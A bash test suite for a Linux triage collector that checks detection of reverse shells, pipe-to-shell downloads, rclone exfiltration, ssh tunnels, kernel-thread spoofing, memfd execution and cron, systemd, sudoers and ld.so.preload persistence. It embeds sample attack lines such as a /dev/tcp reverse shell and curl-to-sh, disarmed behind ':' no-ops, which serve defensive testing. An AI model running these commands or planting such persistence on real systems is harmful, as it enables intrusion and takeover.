#!/usr/bin/env bash
# TATAR Triage Toolkit - new Linux detections (command lines, cron/systemd targets,
# ld.so.preload, shell startup files, sudoers; from 1.18.0 kernel-thread names on
# ordinary programs, programs run from a memory file, Redis-written files, XDG
# autostart; from 1.22.0 rclone and restic by their arguments, a thread named
# like a kernel thread, attacker tools by file name).
#
# The process check runs anywhere: it starts a harmless sleeper whose command
# line carries a reverse-shell pattern behind a ':' no-op, and a plain sleeper
# as the control. The checks that need to write system files run only as root
# on a machine you can throw away: set TATAR_LAB=disposable. They add one file
# each, run the collector, and remove the file again.
#
# Run from the repo root:   bash tests/test-linux-detections.sh
# Exit code: 0 = all checks passed, 1 = at least one failed.
set -u
HERE="$(cd "$(dirname "$0")" && pwd)"
COLLECTOR="${1:-$HERE/../linux/tatar-linux.sh}"
command -v python3 >/dev/null 2>&1 || { echo "SKIP  python3 is needed to read findings.json"; exit 0; }
W="$(mktemp -d)"; PIDS=""; CLEAN=""
cleanup() { for p in $PIDS; do kill -9 "$p" 2>/dev/null; done; for f in $CLEAN; do rm -rf "$f" 2>/dev/null; done; rm -rf "$W"; }
trap cleanup EXIT
PASS=0; FAIL=0
check() { if [ "$2" = 1 ]; then PASS=$((PASS+1)); printf '  PASS  %s\n' "$1"; else FAIL=$((FAIL+1)); printf '  FAIL  %s  %s\n' "$1" "${3:-}"; fi; }

# run MODULES TAG -> findings.json path in $RUNJSON
run() {
    local out="$W/out-$2"
    timeout 150 bash "$COLLECTOR" --modules "$1" --silent --output "$out" >"$W/$2.log" 2>&1
    RUNJSON="$(ls -d "$out"/*/ 2>/dev/null | head -n1)findings.json"
}
# count TAG-less: findings whose message contains $1
count() { python3 -c 'import json,sys; d=json.load(open(sys.argv[1],encoding="utf-8")); print(sum(1 for f in d["findings"] if sys.argv[2] in f.get("message","")))' "$RUNJSON" "$1" 2>/dev/null || echo -1; }

# --- process command lines (any user) ---
bash -c 'sleep 90; : bash -i >& /dev/tcp/203.0.113.9/4444' & PIDS="$PIDS $!"
bash -c 'sleep 90; : curl http://203.0.113.9/x.sh | sh' & PIDS="$PIDS $!"
sleep 1
run process hit
check "reverse-shell command line is reported"       "$([ "$(count 'reverse shell or pipe-to-shell')" -ge 2 ] && echo 1 || echo 0)" "got $(count 'reverse shell or pipe-to-shell')"
for p in $PIDS; do kill -9 "$p" 2>/dev/null; done; PIDS=""
sleep 1
bash -c 'sleep 90; : plain control' & PIDS="$PIDS $!"
sleep 1
run process ctl
check "control run: no command-line finding (collector does not flag itself)" "$([ "$(count 'reverse shell or pipe-to-shell')" = 0 ] && echo 1 || echo 0)" "got $(count 'reverse shell or pipe-to-shell')"

# --- 1.22.0: rclone by its arguments, a thread named kworker, a tool by name (any user) ---
for p in $PIDS; do kill -9 "$p" 2>/dev/null; done; PIDS=""
bash -c 'sleep 90; : rclone copy /srv/data remote:bk --transfers 8' & PIDS="$PIDS $!"; disown
python3 -c '
import ctypes, threading, time
def t():
    ctypes.CDLL(None).prctl(15, b"kworker/0:9", 0, 0, 0)
    time.sleep(90)
threading.Thread(target=t, daemon=True).start()
time.sleep(90)
' & PIDS="$PIDS $!"; disown
: > "$W/chisel"
sleep 2
run process,indicators l122
check "rclone copying to a remote is reported from its arguments" "$([ "$(count 'Exfiltration tool command line')" -ge 1 ] && echo 1 || echo 0)" "got $(count 'Exfiltration tool command line')"
check "a thread named like a kernel thread is reported"           "$([ "$(count 'Thread of an ordinary program is named like a kernel thread')" -ge 1 ] && echo 1 || echo 0)" "got $(count 'Thread of an ordinary program')"
check "a tunnel tool dropped in /tmp is reported by name"         "$([ "$(count 'Attacker-favoured tool in a temp or user folder')" -ge 1 ] && echo 1 || echo 0)" "got $(count 'Attacker-favoured tool')"
for p in $PIDS; do kill -9 "$p" 2>/dev/null; done; PIDS=""
rm -f "$W/chisel"

# --- 1.23.0: a tunnel and a server process that starts a shell (any user) ---
bash -c 'sleep 90; : ssh -fN -R 9000:localhost:22 bot@203.0.113.7' & PIDS="$PIDS $!"; disown
cp "$(command -v bash)" "$W/nginx"
"$W/nginx" -c 'sh -c "sleep 90; :"; :' & PIDS="$PIDS $!"; disown
sleep 2
run process l123
check "an ssh reverse forward is reported as a tunnel"  "$([ "$(count 'Tunnel command line')" -ge 1 ] && echo 1 || echo 0)" "got $(count 'Tunnel command line')"
check "a shell started by nginx is reported"            "$([ "$(count 'Server process started a shell')" -ge 1 ] && echo 1 || echo 0)" "got $(count 'Server process started a shell')"
for p in $PIDS; do kill -9 "$p" 2>/dev/null; done; PIDS=""
pkill -9 -f "$W/nginx" 2>/dev/null
FN="$(awk '$0 ~ "^server_shell_label\\(\\) \\{" { grab = 1 } grab { print } grab && /^\}/ { exit }' "$COLLECTOR")"
eval "$FN"
ssl() { server_shell_label "$1" "$2" || echo none; }
check "nginx -> id is High"                 "$(case "$(ssl nginx id)" in High*) echo 1 ;; *) echo 0 ;; esac)" "$(ssl nginx id)"
check "php-fpm8.2 -> sh is Review"           "$(case "$(ssl php-fpm8.2 sh)" in Review*) echo 1 ;; *) echo 0 ;; esac)" "$(ssl php-fpm8.2 sh)"
check "postgres -> bash is Review"           "$(case "$(ssl postgres bash)" in Review*) echo 1 ;; *) echo 0 ;; esac)"
check "sshd -> bash is not a server shell"   "$([ "$(ssl sshd bash)" = none ] && echo 1 || echo 0)"
check "node -> sh is not judged"             "$([ "$(ssl node sh)" = none ] && echo 1 || echo 0)"
check "nginx -> nginx is not a shell"        "$([ "$(ssl nginx nginx)" = none ] && echo 1 || echo 0)"

# --- finding ids are unique (any user) ---
run process,network,indicators,sessions,users ids-any
check "every finding id in a run is different" "$(python3 -c 'import json,sys; d=json.load(open(sys.argv[1],encoding="utf-8"))["findings"]; ids=[f["id"] for f in d]; print(1 if len(set(ids))==len(ids) else 0)' "$RUNJSON")"

# --- 1.18.0: pure helpers, lifted from the collector by text ---
for f in kthread_spoof rdb_header xdg_exec_risk memfd_runtime_parent; do
    FN="$(awk -v f="$f" '$0 ~ "^" f "\\(\\) \\{" { grab = 1 } grab { print } grab && /^\}/ { exit }' "$COLLECTOR")"
    case "$FN" in *"$f()"*) eval "$FN" ;; *) check "$f is in the collector" 0; continue ;; esac
done
ks() { if kthread_spoof "$1" "$2" "$3"; then echo 1; else echo 0; fi; }
check "kworker name on an ordinary program (parent 1234) is a disguise" "$(ks 'kworker/u8:1' 1234 4321)"
check "a real kworker (parent kthreadd, PID 2) is not"                 "$([ "$(ks 'kworker/0:1' 2 77)" = 0 ] && echo 1 || echo 0)"
check "kthreadd itself (PID 2, parent 0) is not"                       "$([ "$(ks kthreadd 0 2)" = 0 ] && echo 1 || echo 0)"
check "ksoftirqd name with parent 1 is a disguise"                     "$(ks 'ksoftirqd/0' 1 900)"
check "an ordinary name is never a disguise"                           "$([ "$(ks sshd 1 900)" = 0 ] && echo 1 || echo 0)"
check "kate (starts with k) is not a kernel thread name"               "$([ "$(ks kate 1500 1600)" = 0 ] && echo 1 || echo 0)"
printf 'REDIS0009\372\011redis-ver\0056.2.20\n\nssh-ed25519 AAAAC3Nza lab@x\n\n' > "$W/rdb1"
printf 'ssh-ed25519 AAAAC3Nza lab@x REDIS0009\n' > "$W/rdb2"
printf 'REDIS' > "$W/rdb3"; : > "$W/rdb4"
printf 'REDISXXXX junk\n' > "$W/rdb5"
check "a file that starts with a Redis header is caught"            "$(rdb_header "$W/rdb1" && echo 1 || echo 0)"
check "the header words later in a line are not"                    "$(rdb_header "$W/rdb2" && echo 0 || echo 1)"
check "REDIS alone (too short) is not"                              "$(rdb_header "$W/rdb3" && echo 0 || echo 1)"
check "an empty file is not"                                        "$(rdb_header "$W/rdb4" && echo 0 || echo 1)"
check "REDIS without the four-digit version is not"                 "$(rdb_header "$W/rdb5" && echo 0 || echo 1)"
check "a missing file is not"                                       "$(rdb_header "$W/nope" && echo 0 || echo 1)"
mr() { if memfd_runtime_parent "$1"; then echo 1; else echo 0; fi; }
check "memfd under containerd-shim-runc-v2 is the runtime's moment" "$(mr containerd-shim-runc-v2)"
check "memfd under conmon (podman) is the runtime's moment"         "$(mr conmon)"
check "memfd under crun is the runtime's moment"                    "$(mr crun)"
check "memfd under bash is not"                                     "$([ "$(mr bash)" = 0 ] && echo 1 || echo 0)"
check "memfd under systemd is not"                                  "$([ "$(mr systemd)" = 0 ] && echo 1 || echo 0)"
check "memfd with an unreadable parent is not excused"              "$([ "$(mr '')" = 0 ] && echo 1 || echo 0)"
xr() { xdg_exec_risk "$1" || printf none; }
check "XDG Exec from /tmp"                       "$(case "$(xr '/tmp/.x/run')" in *temporary*) echo 1 ;; *) echo 0 ;; esac)" "$(xr '/tmp/.x/run')"
check "XDG Exec from a hidden folder in a home"  "$(case "$(xr '/home/u/.bloodnet/bloodnet bot --c2 203.0.113.9:4444')" in *hidden*'(.bloodnet)'*) echo 1 ;; *) echo 0 ;; esac)" "$(xr '/home/u/.bloodnet/bloodnet bot')"
check "XDG Exec that pipes a download to a shell" "$(case "$(xr "sh -c 'curl -s http://203.0.113.9/a | bash'")" in *download*) echo 1 ;; *) echo 0 ;; esac)"
check "XDG Exec that decodes base64 for a shell"  "$(case "$(xr 'bash -c "echo aGk= | base64 -d | sh"')" in *download*) echo 1 ;; *) echo 0 ;; esac)"
check "XDG Exec of a packaged program is quiet"   "$([ "$(xr '/usr/bin/gnome-software --gapplication-service')" = none ] && echo 1 || echo 0)"
check "XDG Exec under .local/share is quiet"      "$([ "$(xr '/home/u/.local/share/JetBrains/Toolbox/bin/jetbrains-toolbox --minimize')" = none ] && echo 1 || echo 0)"
check "XDG Exec with env and %U is quiet"         "$([ "$(xr 'env GDK_BACKEND=x11 /opt/discord/Discord %U')" = none ] && echo 1 || echo 0)"
check "XDG Exec under .config is quiet"           "$([ "$(xr '/home/u/.config/autostart-scripts/sync.sh')" = none ] && echo 1 || echo 0)"
check "XDG Exec under a Flatpak .var path is quiet" "$([ "$(xr '/home/u/.var/app/com.x/run')" = none ] && echo 1 || echo 0)"

# --- 1.18.0: in a real run (any user) ---
python3 -c 'import ctypes,time; ctypes.CDLL(None).prctl(15, b"kworker/u8:1", 0, 0, 0); time.sleep(90)' & PIDS="$PIDS $!"; kp=$!
# MFD_EXEC (0x10) first: a kernel with vm.memfd_noexec set refuses to run a
# memory file created without it; an older kernel rejects the flag itself.
# The program is bash, not sleep: a multi-call sleep (uutils coreutils, on the
# CI runner) refuses to run when its file name is not its own. "; :" keeps
# bash from replacing itself with sleep.
python3 -c '
import os, sys
try:
    fd = os.memfd_create("tatarlab", 0x10)
except OSError:
    fd = os.memfd_create("tatarlab", 0)
os.write(fd, open(os.path.realpath("/bin/bash"), "rb").read())
os.execv("/proc/self/fd/%d" % fd, ["bash", "-c", "sleep 90; :"])' 2>"$W/memfd.err" & PIDS="$PIDS $!"; mp=$!
sleep 1
mexe="$(readlink "/proc/$mp/exe" 2>/dev/null)"
run process mem
check "a program named kworker is a High finding" "$(python3 -c 'import json,sys; d=json.load(open(sys.argv[1],encoding="utf-8"))["findings"]; print(1 if any(f["severity"]=="High" and "named like a kernel thread" in f["message"] and "PID "+sys.argv[2] in f["message"] for f in d) else 0)' "$RUNJSON" "$kp")"
case "$mexe" in
    /memfd:*)
        check "a program run from a memory file is a High finding" "$(python3 -c 'import json,sys; d=json.load(open(sys.argv[1],encoding="utf-8"))["findings"]; print(1 if any(f["severity"]=="High" and "memfd, PID "+sys.argv[2] in f["message"] for f in d) else 0)' "$RUNJSON" "$mp")" "exe $mexe"
        check "the memory-file program is not also reported as a deleted binary" "$(python3 -c 'import json,sys; d=json.load(open(sys.argv[1],encoding="utf-8"))["findings"]; print(0 if any("DELETED binary (PID "+sys.argv[2]+")" in f["message"] for f in d) else 1)' "$RUNJSON" "$mp")" ;;
    *)
        echo "  SKIP  memory-file program: this kernel would not run one ($(head -c 200 "$W/memfd.err" 2>/dev/null | tr '\n' ' '))" ;;
esac
check "the kworker finding carries ruleId LNX-PROC-KTHREAD-SPOOF" "$(python3 -c 'import json,sys; d=json.load(open(sys.argv[1],encoding="utf-8"))["findings"]; print(1 if any(f.get("ruleId")=="LNX-PROC-KTHREAD-SPOOF" and "PID "+sys.argv[2] in f["message"] for f in d) else 0)' "$RUNJSON" "$kp")"
check "every finding in the run carries a listed ruleId" "$(python3 -c 'import json,sys,re; d=json.load(open(sys.argv[1],encoding="utf-8"))["findings"]; ids={r["id"] for r in json.load(open(sys.argv[2],encoding="utf-8"))["rules"]}; print(1 if d and all(f.get("ruleId") in ids for f in d) else 0)' "$RUNJSON" "$HERE/../schema/rules.json")"
# allowlist rules[]: a listed ruleId hides that check's findings, with the id as the reason
printf '{"rules":["LNX-PROC-KTHREAD-SPOOF"]}' > "$W/al-rules.json"
alout="$W/out-alrules"
timeout 150 bash "$COLLECTOR" --modules process --silent --allowlist "$W/al-rules.json" --output "$alout" >"$W/alrules.log" 2>&1
ALJSON="$(ls -d "$alout"/*/ 2>/dev/null | head -n1)findings.json"
check "allowlist rules[] suppresses the listed check and names it" "$(python3 -c 'import json,sys; d=json.load(open(sys.argv[1],encoding="utf-8"))["findings"]; k=[f for f in d if f.get("ruleId")=="LNX-PROC-KTHREAD-SPOOF"]; print(1 if k and all(f["suppressed"] and f["suppressReason"]=="allowlist rule: LNX-PROC-KTHREAD-SPOOF" for f in k) else 0)' "$ALJSON")"
check "allowlist rules[] leaves other checks active" "$(python3 -c 'import json,sys; d=json.load(open(sys.argv[1],encoding="utf-8"))["findings"]; o=[f for f in d if f.get("ruleId")!="LNX-PROC-KTHREAD-SPOOF"]; print(1 if not o or not any(f["suppressed"] for f in o) else 0)' "$ALJSON")"
check "no real kernel thread is reported" "$(python3 -c 'import json,sys; d=json.load(open(sys.argv[1],encoding="utf-8"))["findings"]; print(1 if sum(1 for f in d if "named like a kernel thread" in f["message"])==1 else 0)' "$RUNJSON")"
for p in $PIDS; do kill -9 "$p" 2>/dev/null; done; PIDS=""
if [ -n "${HOME:-}" ] && [ -d "$HOME" ] && [ -w "$HOME" ]; then
    xd="$HOME/.config/autostart"; xmk=0
    [ -d "$xd" ] || { mkdir -p "$xd" && xmk=1; }
    printf '[Desktop Entry]\nType=Application\nName=tatar-lab\nExec=/tmp/tatar-lab-xdg --quiet\n' > "$xd/tatar-lab-xdg.desktop"; CLEAN="$CLEAN $xd/tatar-lab-xdg.desktop"
    run persistence xdg
    check "XDG autostart entry starting from /tmp is reported" "$([ "$(count 'XDG autostart entry starts a program from a temporary directory')" -ge 1 ] && echo 1 || echo 0)"
    rm -f "$xd/tatar-lab-xdg.desktop"; [ "$xmk" = 1 ] && rmdir "$xd" 2>/dev/null; CLEAN=""
    run persistence xdg-ctl
    check "control run: no XDG finding once the entry is gone" "$([ "$(count 'XDG autostart entry starts a program from a temporary directory')" = 0 ] && echo 1 || echo 0)"
fi

# --- privileged checks ---
if [ "$(id -u)" = 0 ] && [ "${TATAR_LAB:-}" = disposable ]; then
    # ld.so.preload
    if [ ! -e /etc/ld.so.preload ]; then
        printf '/usr/lib/libtatar-lab-none.so\n' > /etc/ld.so.preload; CLEAN="$CLEAN /etc/ld.so.preload"
        run persistence preload
        check "ld.so.preload entry is High" "$([ "$(count 'ld.so.preload')" -ge 1 ] && echo 1 || echo 0)"
        rm -f /etc/ld.so.preload; CLEAN=""
        run persistence preload-ctl
        check "ld.so.preload removed: finding gone" "$([ "$(count 'ld.so.preload')" = 0 ] && echo 1 || echo 0)"
    fi
    # cron
    printf '* * * * * root /tmp/tatar-lab-cron.sh\n' > /etc/cron.d/tatar-lab; CLEAN="$CLEAN /etc/cron.d/tatar-lab"
    run persistence cron
    check "cron entry running from /tmp is reported" "$([ "$(count 'Cron entry runs a program from a temporary directory')" -ge 1 ] && echo 1 || echo 0)"
    rm -f /etc/cron.d/tatar-lab; CLEAN=""
    # a cron file written by Redis
    printf 'REDIS0009\372\011redis-ver\0056.2.20\n\n* * * * * root /tmp/tatar-lab-redis.sh\n\n' > /etc/cron.d/tatar-lab-redis; CLEAN="$CLEAN /etc/cron.d/tatar-lab-redis"
    run persistence redis
    check "cron file written by Redis is High" "$([ "$(count 'Cron file was written by Redis')" -ge 1 ] && echo 1 || echo 0)"
    rm -f /etc/cron.d/tatar-lab-redis; CLEAN=""
    # systemd unit
    printf '[Service]\nExecStart=/tmp/tatar-lab-unit\n' > /etc/systemd/system/tatar-lab.service; CLEAN="$CLEAN /etc/systemd/system/tatar-lab.service"
    run persistence unit
    check "systemd unit starting from /tmp is reported" "$([ "$(count 'systemd unit starts a program from a temporary directory')" -ge 1 ] && echo 1 || echo 0)"
    rm -f /etc/systemd/system/tatar-lab.service; CLEAN=""
    # sudoers
    printf 'tatarlab ALL=(ALL) NOPASSWD: ALL\n' > /etc/sudoers.d/tatar-lab; chmod 440 /etc/sudoers.d/tatar-lab; CLEAN="$CLEAN /etc/sudoers.d/tatar-lab"
    run indicators sudo
    check "sudoers NOPASSWD is reported" "$([ "$(count 'sudoers grants NOPASSWD')" -ge 1 ] && echo 1 || echo 0)"
    rm -f /etc/sudoers.d/tatar-lab; CLEAN=""
    # sudoers credential caching
    printf 'Defaults timestamp_timeout=-1\nDefaults !tty_tickets\n' > /etc/sudoers.d/tatar-lab; chmod 440 /etc/sudoers.d/tatar-lab; CLEAN="$CLEAN /etc/sudoers.d/tatar-lab"
    run indicators sudocache
    check "sudoers credential caching is reported" "$([ "$(count 'sudoers keeps sudo credentials cached')" -ge 2 ] && echo 1 || echo 0)" "got $(count 'sudoers keeps sudo credentials cached')"
    rm -f /etc/sudoers.d/tatar-lab; CLEAN=""
    run indicators sudocache-ctl
    check "control run: no credential-caching finding" "$([ "$(count 'sudoers keeps sudo credentials cached')" = 0 ] && echo 1 || echo 0)"
    # deleted binary: replaced by its package (an upgrade) is Review, gone for good is High
    if command -v dpkg >/dev/null 2>&1 && dpkg -S /usr/bin/sleep >/dev/null 2>&1; then
        cp -p /usr/bin/sleep /usr/bin/.tatarlab-sleep
        /usr/bin/sleep 90 & PIDS="$PIDS $!"; rp=$!
        mv -f /usr/bin/.tatarlab-sleep /usr/bin/sleep
        cp /usr/bin/sleep /usr/local/bin/tatarlab-gone; /usr/local/bin/tatarlab-gone 90 & PIDS="$PIDS $!"; gp=$!
        rm -f /usr/local/bin/tatarlab-gone
        sleep 1
        run process deleted
        check "binary replaced by its package (upgrade): Review" "$(python3 -c 'import json,sys; d=json.load(open(sys.argv[1],encoding="utf-8"))["findings"]; print(1 if any(f["severity"]=="Review" and "its package has since replaced (PID "+sys.argv[2]+")" in f["message"] for f in d) else 0)' "$RUNJSON" "$rp")"
        check "binary gone for good: High" "$(python3 -c 'import json,sys; d=json.load(open(sys.argv[1],encoding="utf-8"))["findings"]; print(1 if any(f["severity"]=="High" and "DELETED binary (PID "+sys.argv[2]+")" in f["message"] for f in d) else 0)' "$RUNJSON" "$gp")"
        kill -9 "$rp" "$gp" 2>/dev/null
    fi
    # finding ids: two findings raised from pipelines in one run must not share an id
    printf '* * * * * root /tmp/tatar-lab-cron.sh\n' > /etc/cron.d/tatar-lab; CLEAN="$CLEAN /etc/cron.d/tatar-lab"
    printf '[Service]\nExecStart=/tmp/tatar-lab-unit\n' > /etc/systemd/system/tatar-lab.service; CLEAN="$CLEAN /etc/systemd/system/tatar-lab.service"
    run persistence ids
    check "two findings from pipelines in one run carry different ids" "$(python3 -c 'import json,sys; d=json.load(open(sys.argv[1],encoding="utf-8"))["findings"]; ids=[f["id"] for f in d]; print(1 if len(d)>=2 and len(set(ids))==len(ids) else 0)' "$RUNJSON")" "ids: $(python3 -c 'import json,sys; print([f["id"] for f in json.load(open(sys.argv[1],encoding="utf-8"))["findings"]])' "$RUNJSON")"
    rm -f /etc/cron.d/tatar-lab /etc/systemd/system/tatar-lab.service; CLEAN=""
else
    echo "  SKIP  privileged checks (need root and TATAR_LAB=disposable)"
fi

echo; echo "RESULT  passed: $PASS  failed: $FAIL"
[ "$FAIL" = 0 ]
